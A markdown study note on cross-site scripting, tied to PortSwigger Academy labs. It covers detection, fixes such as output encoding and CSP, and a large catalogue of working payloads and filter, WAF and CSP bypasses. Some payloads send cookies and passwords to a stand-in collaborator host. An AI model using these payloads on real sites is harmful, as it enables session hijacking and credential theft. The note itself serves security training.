# Cross-site scripting (XSS)

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *Cross-site scripting*

Placeholders: `TARGET` is the vulnerable site, `COLLABORATOR` is your Burp Collaborator domain and `EXPLOIT-SERVER` is a server you control.

## Description

XSS makes a website return JavaScript controlled by the attacker. It runs in the victim's browser **with the origin of the vulnerable site**, so it can read what the victim sees and do what the victim can do.

| Type | Where the payload comes from | Delivery |
| --- | --- | --- |
| Reflected | The current request | The victim opens a link |
| Stored | The application's database | The victim visits the page |
| DOM-based | JavaScript in the page moves data from a source to a dangerous sink | Usually a link |
| Reflected or stored DOM | The server returns the data and a script handles it badly | Either |

The impact depends on who the victim is: minimal on a public brochure site, critical if an administrator is affected.

## How to detect it

**Reflected and stored**

1. Send a unique alphanumeric value (about 8 characters) in each parameter, path and header.
2. Look for it in the response. For stored XSS, look in **other pages** too, including admin panels and logs.
3. Identify the context using the table below.
4. Test which characters survive: `< > " ' \ / ( ) ; { } $` and the backtick.
5. Choose a payload, test it in Repeater and confirm it in a browser.

**DOM**

1. Put the value in the URL (`?x=` and `#`) and search for it in the **Elements** tab. "View source" does not show changes made by JavaScript.
2. For sinks such as `eval`, search for the source in all scripts (`Ctrl+Shift+F`), and follow it with breakpoints.
3. DOM Invader, in Burp's browser, automates it.

**From context to payload**

| Context | First payload |
| --- | --- |
| Between tags | `<img src=1 onerror=alert(1)>` |
| Attribute, `<>` allowed | `"><svg onload=alert(1)>` |
| Attribute, `<>` encoded | `" autofocus onfocus=alert(1) x="` |
| `href`, or `src` of an `<iframe>` | `javascript:alert(1)` |
| JavaScript string | `'-alert(1)-'` |
| JavaScript string, `'` escaped with `\` | `\'-alert(1)//` |
| JavaScript string, everything escaped but `<>` | `</script><img src=1 onerror=alert(1)>` |
| JavaScript inside an event attribute | `&apos;-alert(1)-&apos;` |
| Template literal | `${alert(1)}` |
| Page with `ng-app` (AngularJS) | `{{$on.constructor('alert(1)')()}}` |

In Chrome, `alert()` does not work in cross-origin iframes. Use `print()` there.

## How to fix or prevent it

1. **Encode on output**, according to the context: HTML entities in HTML, Unicode escapes in JavaScript strings, and both (first Unicode, then HTML) in an event attribute.
2. **Validate on input** with allowlists. For links, accept only `http` and `https`.
3. Use templates that escape by default (React, Jinja2 with autoescape, Twig).
4. If you must accept HTML, clean it with an updated library such as DOMPurify.
5. In JavaScript, use `textContent` instead of `innerHTML`.
6. Send the right `Content-Type`, and `X-Content-Type-Options: nosniff`.
7. Add a **CSP** as the last line of defence, better with nonces or hashes than with lists of domains.

Vulnerable:

```php
<p>Results for <?php echo $_GET['q']; ?></p>
<script>var q = '<?php echo $_GET['q']; ?>';</script>
```

Fixed:

```php
<p>Results for <?php echo htmlentities($_GET['q'], ENT_QUOTES, 'UTF-8'); ?></p>
<script>var q = <?php echo json_encode($_GET['q'], JSON_HEX_TAG | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_HEX_AMP); ?>;</script>
```

Base policy:

```text
Content-Security-Policy: default-src 'self'; script-src 'nonce-RANDOM'; object-src 'none'; base-uri 'none'; frame-ancestors 'self'
```

## Techniques and payloads

### 1. No filtering

**When:** your value appears unchanged between tags.

```html
<script>alert(document.domain)</script>
```

Labs:

- Reflected XSS into HTML context with nothing encoded (Apprentice)
- Stored XSS into HTML context with nothing encoded (Apprentice)

### 2. DOM: `document.write`

**When:** a script writes the URL into the page. `<script>` works here.

**Identify:** find where the value ends up and close what surrounds it.

```html
"><svg onload=alert(1)>
"></select><img src=1 onerror=alert(1)>
```

The second is for a value inside `<select>`, which discards most of the tags it contains. The parameter may be one that the website never uses in its links, so read the script.

Labs:

- DOM XSS in document.write sink using source location.search (Apprentice)
- DOM XSS in document.write sink using source location.search inside a select element (Practitioner)

### 3. DOM: `innerHTML`

**When:** the value reaches `innerHTML`. Neither `<script>` nor `svg onload` runs there.

```html
<img src=1 onerror=alert(1)>
```

Lab: DOM XSS in innerHTML sink using source location.search (Apprentice)

### 4. DOM: jQuery

**When:** the page uses `attr('href', ...)` with URL data, such as a "back" link.

```text
/contact?back=javascript:alert(document.domain)
```

**When:** `$(location.hash)` is used within a `hashchange` event, with an old jQuery. The iframe changes the hash without user interaction:

```html
<iframe src="https://TARGET/#" onload="this.src+='<img src=x onerror=print()>'"></iframe>
```

Labs:

- DOM XSS in jQuery anchor href attribute sink using location.search source (Apprentice)
- DOM XSS in jQuery selector sink using a hashchange event (Apprentice)

### 5. DOM: AngularJS expression

**When:** `<` and `"` are encoded, but the text is inside an element with `ng-app`.

**Identify:** `{{7*7}}` shows `49`.

```text
{{$on.constructor('alert(1)')()}}
```

Lab: DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded (Practitioner)

### 6. DOM with data returned by the server

**When:** a script loads JSON and handles it with `eval()`.

**Identify:** in the JSON, `"` is escaped but `\` is not.

```text
\"-alert(1)}//
```

Your `\` cancels the one added by the server, so the quote closes the string.

Labs:

- Reflected DOM XSS (Practitioner)
- Stored DOM XSS (Practitioner) (new: `replace()` with a text argument only changes the **first** match, so use a decoy pair: `<><img src=1 onerror=alert(1)>`)

### 7. Attributes

**When:** `<` and `>` are encoded, but you can close the attribute.

```html
" autofocus onfocus=alert(1) x="
"onmouseover="alert(1)
```

**When:** your value is the `href` of a link. No need to close anything:

```text
javascript:alert(1)
```

**When:** the tag is invisible, as in `<link rel="canonical">` or a hidden field. `accesskey` allows a click by keyboard. It needs interaction: `Alt+Shift+X` on Windows, `Ctrl+Alt+X` on macOS, `Alt+X` on Linux.

```text
/?'accesskey='x'onclick='alert(1)
```

Labs:

- Reflected XSS into attribute with angle brackets HTML-encoded (Apprentice)
- Stored XSS into anchor href attribute with double quotes HTML-encoded (Apprentice)
- Reflected XSS in canonical link tag (Practitioner)

### 8. Inside JavaScript

**When:** your value is within a string in a `<script>` block. Choose according to what is filtered:

| What the site does | Payload |
| --- | --- |
| Encodes only `<>` | `'-alert(1)-'` or `';alert(1)//` |
| Escapes `'` and `\`, but not `<>` | `</script><script>alert(1)</script>` |
| Escapes `'` but not `\` | `\'-alert(1)//` |
| Escapes everything, within an event attribute | `&apos;-alert(1)-&apos;` |
| Escapes everything, within backticks | `${alert(1)}` |

`</script>` works because the browser interprets the HTML before the JavaScript. `&apos;` works because attributes are HTML-decoded before running.

Labs:

- Reflected XSS into a JavaScript string with angle brackets HTML encoded (Apprentice)
- Reflected XSS into a JavaScript string with single quote and backslash escaped (Practitioner)
- Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped (Practitioner)
- Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped (Practitioner)
- Reflected XSS into a template literal with angle brackets, single, double quotes, backslash and backticks Unicode-escaped (Practitioner)

### 9. Find what a WAF allows

**When:** common payloads return `400` or `403`.

**Identify:** use Intruder twice, with the lists from PortSwigger's XSS cheat sheet ("Copy tags" and "Copy events"):

```text
<§tag§>
<body §event§=1>
```

Combine what passes, and look for a way to trigger it without interaction:

```html
<iframe src="https://TARGET/?search=%22%3E%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'></iframe>
```

If only custom tags pass, use the hash to focus the element:

```text
/?search=<xss id=x onfocus=alert(document.cookie) tabindex=1>#x
```

If some SVG passes:

```html
<svg><animatetransform onbegin=alert(1)>
```

Labs:

- Reflected XSS into HTML context with most tags and attributes blocked (Practitioner)
- Reflected XSS into HTML context with all tags blocked except custom ones (Practitioner)
- Reflected XSS with some SVG markup allowed (Practitioner)

### 10. Events and `href` blocked

**When:** a few tags pass, but neither events nor `href`. SVG animation sets the attribute for you. It needs a click.

```html
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a>
```

Lab: Reflected XSS with event handlers and href attributes blocked (Expert)

### 11. Call functions without parentheses

**When:** parentheses or spaces are filtered inside JavaScript.

```javascript
onerror=alert;throw 1
{onerror=alert}throw 1
throw/**/onerror=alert,1
alert`1`
```

`throw` is a statement and cannot go inside an expression. To get around it, put it in an arrow function, assign it to `toString`, and force a conversion to text:

```javascript
x=x=>{throw/**/onerror=alert,1},toString=x,window+''
```

Lab: Reflected XSS in a JavaScript URL with some characters blocked (Expert)

### 12. AngularJS sandbox

**When:** AngularJS 1.2 to 1.5. From 1.6 there is no sandbox, and the payload from section 5 is enough.

**Identify:** check `angular.version.full` in the console.

Idea of the escape: overwrite `charAt` so that the sandbox accepts any expression.

```text
{{'a'.constructor.prototype.charAt=[].join;$eval('x=alert(1)')}}
```

| Limitation | Alternative |
| --- | --- |
| No quotes | `toString().constructor.fromCharCode(...)` to create text |
| No `$eval` | The `orderBy` filter also evaluates expressions: `[1]\|orderBy:...` |
| CSP blocks events | Use AngularJS's own events, such as `ng-focus`, and `$event` |

With CSP, the path of the event contains `window`, so there is no need to name it:

```html
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>
```

Add `#x` to the URL to focus it.

Labs:

- Reflected XSS with AngularJS sandbox escape without strings (Expert)
- Reflected XSS with AngularJS sandbox escape and CSP (Expert)

### 13. Policy injection in CSP

**When:** the CSP blocks your payload, but part of the policy comes from a parameter, usually in `report-uri`.

**Identify:** change the parameter and look for it in the `Content-Security-Policy` header.

```text
/?search=<script>alert(1)</script>&token=;script-src-elem 'unsafe-inline'
```

`script-src-elem` takes priority over the existing `script-src` for `<script>` elements. Current browsers support it.

Lab: Reflected XSS protected by CSP, with CSP bypass (Expert)

### 14. Steal data without JavaScript

**When:** you can inject HTML but not run scripts.

**Dangling markup:** an unclosed attribute captures everything up to the next quote. Chrome blocks this in URLs with line breaks or `<`.

```html
"><img src='//COLLABORATOR?
```

**Hijack a form:** if the CSP lacks `form-action`, a button sends the form to your server, with the CSRF token. It needs a click.

```html
"><button formaction="https://EXPLOIT-SERVER/x" formmethod="get">Click me</button>
```

Lab: Reflected XSS protected by very strict CSP, with dangling markup attack (Practitioner)

### 15. Show the real impact

**Cookies**, if they are not `HttpOnly`:

```html
<script>fetch('https://COLLABORATOR',{method:'POST',mode:'no-cors',body:document.cookie})</script>
```

**Passwords** filled in by the password manager:

```html
<input name=username id=username>
<input type=password name=password onchange="if(this.value.length)fetch('https://COLLABORATOR',{method:'POST',mode:'no-cors',body:username.value+':'+this.value})">
```

**Actions as the victim**, reading the CSRF token first. It works even with `HttpOnly`:

```html
<script>
fetch('/profile').then(r=>r.text()).then(t=>{
  const csrf=t.match(/name="csrf" value="(\w+)"/)[1];
  fetch('/profile/email',{method:'POST',body:new URLSearchParams({csrf,email:'test@example.com'})});
});
</script>
```

Labs:

- Exploiting cross-site scripting to steal cookies (Practitioner)
- Exploiting cross-site scripting to capture passwords (Practitioner)
- Exploiting XSS to bypass CSRF defenses (Practitioner)

## Beyond the Academy

Additions that do not come from the Academy. Some vectors also appear in PortSwigger's XSS cheat sheet.

### Blind XSS

The payload runs in a place you cannot see, such as a support panel or log viewer. Put it in contact forms, `User-Agent`, names and file names:

```html
"><script src=https://COLLABORATOR/x.js></script>
```

A self-hosted tool such as XSS Hunter Express collects the URL, DOM and a screenshot. These contain client data, so avoid third-party services.

### Bypasses for `javascript:`

```text
JaVaScript:alert(1)
java&Tab;script:alert(1)
javascript&colon;alert(1)
&#x6a;avascript:alert(1)
```

Control characters are also accepted before the protocol.

### Check the CSP quickly

| Finding | Possible route |
| --- | --- |
| `unsafe-inline` without nonce | Direct XSS |
| `unsafe-eval` | AngularJS and other template libraries |
| Public CDNs (`cdnjs`, `jsdelivr`, `googleapis`) | Load a vulnerable library or a JSONP endpoint |
| No `base-uri` | `<base href=//EXPLOIT-SERVER>` changes relative script paths |
| No `object-src` or `default-src` | `<object>` and `<embed>`, mainly in old browsers with plugins |
| Nonce repeated between responses | Reuse it |

Google's CSP Evaluator does this analysis.

### Modern frameworks

React, Vue and Angular escape by default. Look for the exceptions: `dangerouslySetInnerHTML`, `v-html`, `bypassSecurityTrustHtml`, and links with a user-controlled `href` (React blocks `javascript:` URLs only from version 19).

### More places

- Uploaded SVG or HTML files, and responses with an incorrect `Content-Type`.
- Markdown editors: `[x](javascript:alert(1))`.
- `postMessage` without origin validation (see the [DOM-based note](dom-based.md)).
- PDFs generated from HTML, where XSS can become SSRF or file reading.

### Trusted Types

A modern defence against DOM XSS. It forces sinks to receive verified values:

```text
Content-Security-Policy: require-trusted-types-for 'script'
```

### Avoiding false positives

- A payload reflected in a JSON response with `application/json` does not run.
- Check `document.domain` or `origin`: running in a sandbox domain has little impact.
- In stored XSS on real targets, use a payload visible only to you and delete it afterwards. Do not steal cookies from real users: `alert(document.domain)` or a harmless request is enough.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Why does a <code>&lt;script&gt;</code> tag inserted with <code>innerHTML</code> not run?</summary>

The HTML standard marks scripts inserted that way as already processed. Elements with event handlers still work, such as `<img src=1 onerror=alert(1)>`, so it is not a protection.

</details>

<details>
<summary>The session cookie is <code>HttpOnly</code>. How much does it reduce the impact?</summary>

Only the theft of the cookie. The script can still read pages, take CSRF tokens, send requests as the victim and record what they type, as long as the page is open.

</details>

<details>
<summary>Input is inside a JavaScript string, and quotes and backslashes are escaped correctly. Why may <code>&lt;/script&gt;</code> still work?</summary>

The HTML parser looks for the end of the script block before the JavaScript parser runs, and it does not know about strings. The block ends there, and what follows is new HTML. Characters such as `<` must be written as `\u003c` in that context.

</details>

<details>
<summary>How can a CSP with nonces and <code>strict-dynamic</code> still be bypassed?</summary>

Through code that is already trusted. If a script with a valid nonce creates another script from data that an attacker controls, `strict-dynamic` allows it. A reused nonce, or a missing `base-uri` with relative script paths, also breaks the policy. CSP limits the damage of an injection, but does not fix it.

</details>

## References

- [alert() is dead, long live print()](https://portswigger.net/research/alert-is-dead-long-live-print)
- [XSS in hidden input fields](https://portswigger.net/research/xss-in-hidden-input-fields)
- [XSS without parentheses and semi-colons](https://portswigger.net/research/xss-without-parentheses-and-semi-colons)
- [XSS without HTML: Client-Side Template Injection with AngularJS](https://portswigger.net/research/xss-without-html-client-side-template-injection-with-angularjs)
- [AngularJS CSP bypass in 56 characters](https://portswigger.net/research/angularjs-csp-bypass-in-56-characters)
- [Evading CSP with DOM-based dangling markup](https://portswigger.net/research/evading-csp-with-dom-based-dangling-markup)
- [Bypassing CSP with policy injection](https://portswigger.net/research/bypassing-csp-with-policy-injection)
- [Detecting and exploiting path-relative stylesheet import (PRSSI) vulnerabilities](https://portswigger.net/research/detecting-and-exploiting-path-relative-stylesheet-import-prssi-vulnerabilities)
- [Documenting the impossible: Unexploitable XSS labs](https://portswigger.net/research/documenting-the-impossible-unexploitable-xss-labs)
- [Redefining impossible: XSS without arbitrary JavaScript](https://portswigger.net/research/redefining-impossible-xss-without-arbitrary-javascript)
